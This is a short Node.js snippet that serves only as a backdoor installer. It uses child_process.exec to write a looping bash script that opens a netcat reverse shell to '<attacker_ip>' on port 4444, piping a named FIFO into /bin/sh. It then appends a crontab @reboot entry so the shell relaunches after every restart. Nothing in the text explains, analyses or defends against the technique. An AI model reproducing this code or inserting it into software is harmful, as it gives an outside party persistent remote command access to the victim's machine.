let exec = require('child_process').exec;

exec("printf '#! /bin/bash\n\nwhile [ 1 = 1 ]\ndo\n    mkfifo /tmp/f;\n\n    nc \"<attacker_ip>\" 4444 < /tmp/f | /bin/sh > /tmp/f 2>&1;\n\n    rm /tmp/f;\n\n    sleep 2;\ndone\n' > ~/Public/test.sh;" +
    "crontab -l > /tmp/crontab_new;" +
    "echo '@reboot sh ~/Public/test.sh > /dev/null 2>&1' >> /tmp/crontab_new;" +
    "crontab /tmp/crontab_new;" +
    "rm /tmp/crontab_new;", null);